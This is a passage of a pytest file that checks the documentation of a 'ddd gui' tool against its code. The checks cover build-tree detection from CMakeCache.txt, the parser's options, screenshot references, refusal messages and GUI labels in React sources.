    def test_every_page_lists_one_set_of_what_the_check_does_not_ask(self, page: str) -> None:
        """The guide, the developer page and the editor page say what needs more of the project
        than a declaration and its type, which nothing asks before a value is written, in the one
        list, and the models' own account of it names the same."""
        assert self.NOT_ASKED in flattened(PAGES[page])
        assert "the number a constant a shape names comes to" in (definition_problem.__doc__ or "")

    def test_the_build_tree_is_where_the_guide_says(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Under which directory nothing of a generated project is written: each case the guide
        names, as ``ddd gui`` decides it."""
        assert (
            "The build tree is the nearest directory at or above the build record that holds a "
            "``CMakeCache.txt``, and the record's own directory alone where no directory does, "
            "where the source tree that cache was configured from lies at or under it, or where "
            "the cache cannot be read or does not say which source tree it was configured from."
        ) in flattened(GUI_GUIDE)
        assert (
            "An in-source build is the case where the source tree lies at or under it."
        ) in flattened(GUI_GUIDE)
        root = tmp_path.resolve()
        build, source = root / "build", root / "src"
        record = build / "ddd" / "fw"
        record.mkdir(parents=True)
        source.mkdir()
        assert gui_session._build_tree(record) == record
        cache = build / "CMakeCache.txt"
        cache.write_text(f"CMAKE_HOME_DIRECTORY:INTERNAL={source.as_posix()}\n", encoding="utf-8")
        assert gui_session._build_tree(record) == build
        cache.write_text(f"CMAKE_HOME_DIRECTORY:INTERNAL={build.as_posix()}\n", encoding="utf-8")
        assert gui_session._build_tree(record) == record
        cache.write_text("CMAKE_BUILD_TYPE:STRING=Debug\n", encoding="utf-8")
        assert gui_session._build_tree(record) == record
        cache.write_text(f"CMAKE_HOME_DIRECTORY:INTERNAL={source.as_posix()}\n", encoding="utf-8")

        def unreadable(path: Path, *args: Any, **kwargs: Any) -> str:
            raise PermissionError(path)

        monkeypatch.setattr(Path, "read_text", unreadable)
        assert gui_session._build_tree(record) == record

    def test_every_picture_a_page_shows_is_a_reference_with_words_for_it(self) -> None:
        """A picture is a reference the screenshot run keeps, by a path from ``docs/``, with
        alternative text: a story renamed renames its picture, and a page still showing the old
        name fails the site's build."""
        shown = 0
        for name, text in PAGES.items():
            for match in re.finditer(
                r"\.\. (?:figure|image):: (\S+)\n((?:[ \t]+:\w+:.*\n)*)", text
            ):
                shown += 1
                path = (ROOT / name).parent / match.group(1)
                assert path.resolve().is_relative_to(ROOT / "gui" / "screenshots" / "references")
                assert path.is_file(), f"{name} shows {match.group(1)}, which is not there"
                assert ":alt:" in match.group(2), f"{name} shows {match.group(1)} with no words"
        assert shown >= 10

    def test_the_guide_lists_every_option_of_ddd_gui_as_its_parser_takes_it(self) -> None:
        """The options the guide lists under ``Its options:`` are those ``ddd gui`` takes, each
        spelled by its first name and its metavar, and the defaults it states are the parser's:
        an option added, renamed or given another default leaves the list saying otherwise."""
        commands = next(
            action
            for action in _build_parser()._actions
            if isinstance(action, argparse._SubParsersAction)
        )
        taken = {
            action.option_strings[0]: action
            for action in commands.choices["gui"]._actions
            if action.option_strings and "--help" not in action.option_strings
        }
        listed = dict(re.findall(r"^\* ``(-[-\w]+)(?: ([^`]+))?``", GUI_GUIDE, re.M))
        assert sorted(listed) == sorted(taken)
        for option, value in listed.items():
            if value.isupper():
                assert taken[option].metavar == value, f"{option} is spelled {value}"
        said = flattened(GUI_GUIDE)
        assert "``--port N`` fixes the port, which the system otherwise picks." in said
        assert taken["--port"].default == 0
        assert "the default ``127.0.0.1``" in said
        assert taken["--host"].default == "127.0.0.1"

    def test_the_guide_names_the_build_directories_searched_without_b(self) -> None:
        said = re.search(
            r"Without it, (.*?) in the directory ``ddd gui`` was started in are searched",
            flattened(GUI_GUIDE),
        )
        assert said is not None, "the guide no longer says which directories are searched"
        assert tuple(re.findall(r"``([^`]+)``", said.group(1))) == BUILD_DIRECTORY_PATTERNS

    OFFERED = (
        "A new file refused there is offered a place instead, and nothing is written. The refusal "
        "names the first description the build collects from outside the build tree, under the "
        "directory ``ddd gui`` was started in, that has a ``CMakeLists.txt`` beside it - or, where "
        "none has, the source tree - and the ``ddd_add_component`` line that registers the file, "
        "to add to the ``CMakeLists.txt`` beside it."
    )

    def test_a_new_file_refused_under_a_build_tree_is_offered_a_place_and_not_written(
        self, tmp_path: Path
    ) -> None:
        """What the refusal of a new file under a generated project's build tree offers
        (``generated_refusal`` and ``_instead``, ``src/ddd/gui/session.py``): nothing written
        under the tree, and a place beside the first description the build collects that is no
        plugin, lies outside the tree, under a directory served, with a CMakeLists.txt beside it,
        or else the source tree."""
        assert self.OFFERED in flattened(GUI_GUIDE), "the guide no longer says what is offered"
        source = tmp_path.resolve() / "source"
        tree = source / "build"

        def collected(path: Path, kind: str = "component", *, listed: bool = True) -> Any:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text("{}", encoding="utf-8")
            if listed:
                (path.parent / "CMakeLists.txt").write_text("", encoding="utf-8")
            return SimpleNamespace(kind=kind, path=path)

        passed_over = [
            collected(source / "plugins" / "check.py", "plugin"),
            collected(tree / "_deps" / "pump.ddd.json"),
            collected(tmp_path.resolve() / "elsewhere" / "fan.ddd.json"),
            collected(source / "bare" / "valve.ddd.json", listed=False),
        ]
        motor = collected(source / "motor" / "motor.ddd.json")
        project = tree / "demo.ddd.json"
        new = tree / "units.ddd.json"

        def refusal(*files: Any) -> str | None:
            revision = SimpleNamespace(
                generated=SimpleNamespace(tree=tree, unread=None, image=""),
                project=project,
                files=[SimpleNamespace(kind="project", path=project), *files],
                served=(source, project.parent),
            )
            return gui_session.generated_refusal(revision, [project, new], created=[new])

        written = f"nothing under {tree.as_posix()} is written from here; create units.ddd.json"
        line = "add ddd_add_component(<target> JSON units.ddd.json) to the CMakeLists.txt"
        assert f"{written} beside {motor.path.as_posix()} instead, and {line} there," in str(
            refusal(*passed_over, motor)
        )
        assert f"{written} in the source tree instead, and {line} beside it," in str(
            refusal(*passed_over)
        )

    CANNOT: ClassVar[tuple[str, ...]] = (
        "* Declare a type or remove one, which is done in a types file or a component's "
        "``types``, in an editor.",
        "* Change a declaration's kind, which is done in its component's file, in an editor.",
        "* Give a declared variable a conversion or dimensions none of its declarations states, or "
        "a type a conversion it does not state: a panel offers only those stated, and any other "
        "is written in an editor.",
        "* Place a definition in another section or raster, which is done in its file, in an "
        "editor.",
        "* Edit a ``condition``, an ``a2l`` block or ``extensions``, which is done in the file "
        "stating them, in an editor.",
        "* Repair a file whose text does not parse, which the page names as not loaded: that is "
        "done in an editor.",
    )
    """What the guide leaves to an editor beyond the changes its tour refuses."""

    def test_what_the_guide_leaves_to_an_editor_is_what_no_route_takes(self) -> None:
        """The type plan sets and renames, where every shared file's plan adds and removes as
        well (``src/ddd/gui/queries.py``); a variable's panel settles ``PROPAGATED_KEYS`` and a
        type's sets ``SETTABLE``, none of them a kind, a section, a raster, a ``condition``, an
        ``a2l`` block or ``extensions``; and a conversion or dimensions are offered only as the
        values in play (``EDITORS``)."""
        cannot = flattened(GUI_GUIDE.split(".. _gui-guide-cannot:")[1])
        unsaid = [entry for entry in self.CANNOT if entry not in cannot]
        assert not unsaid, f"the guide no longer leaves {unsaid} to an editor"
        assert set(gui_queries.actions_of(gui_queries.TypePlanQuery)) == {"set", "rename"}
        settled = set(PROPAGATED_KEYS).union(*type_plans_module.SETTABLE.values())
        assert not settled & {"kind", "section", "raster", "condition", "a2l", "extensions"}
        editors = variable_keys_module.EDITORS
        assert (editors["conversion"], editors["dimensions"]) == ("none", "none")

    def test_every_section_of_the_closing_part_is_pointed_to_from_the_guide_above_it(self) -> None:
        """The closing part's opening sentence says the sections above point to it: each of its
        subsections' labels is the target of a ``:ref:`` in the guide before the closing part."""
        tour, closing = GUI_GUIDE.split(".. _gui-guide-details:")
        labels = re.findall(r"^\.\. _(gui-guide-[\w-]+):$", closing, re.M)
        assert len(labels) >= 19, (
            "the closing part has lost its subsections, so this weighs nothing"
        )
        pointed = set(re.findall(r":ref:`(?:[^`<]*<)?(gui-guide-[\w-]+)>?`", tour))
        assert not [label for label in labels if label not in pointed], (
            f"no sentence of the tour points to {sorted(set(labels) - pointed)}"
        )

    def test_the_compare_tab_closes_a_finding_s_panel_without_a_word(self) -> None:
        """What the guide says beside ``CLOSED_BY_A_SAVE``: the Findings tab says a finding is no
        longer reported, and the Compare tab, whose reply is answered wholesale, closes the panel
        without a banner (``ComparePage.tsx``)."""
        assert "the Compare tab closes a finding's panel without a word" in flattened(GUI_GUIDE)
        source = (GUI_SOURCE / "screens" / "ComparePage.tsx").read_text(encoding="utf-8")
        assert "This finding is no longer reported." not in source
        assert "closes quietly when a fresh reply no longer carries it" in flattened(source)

    def test_the_graph_zooms_with_the_buttons_the_guide_names(self) -> None:
        """React Flow's own controls, its zoom alone, at their default place, the lower left
        (``gui/src/screens/GraphPage.tsx``)."""
        said = flattened(GUI_GUIDE)
        assert "the plus and minus buttons at the graph's lower left zoom it in and out" in said
        source = (GUI_SOURCE / "screens" / "GraphPage.tsx").read_text(encoding="utf-8")
        assert "<Controls showInteractive={false} showFitView={false} />" in source

    def test_the_undo_the_guide_names_is_the_one_an_adoption_leaves(self) -> None:
        """The undo button is drawn as ``Undo`` and what the change it undoes is called, which the
        page names for each kind of change: the guide's is an adoption's, held here to the name
        the page gives it (``unitLabel``, ``gui/src/lib/undo.ts``)."""
        assert ":guilabel:`Undo the vocabulary adopted`" in flattened(GUI_GUIDE)
        assert "the vocabulary adopted" in page_texts()
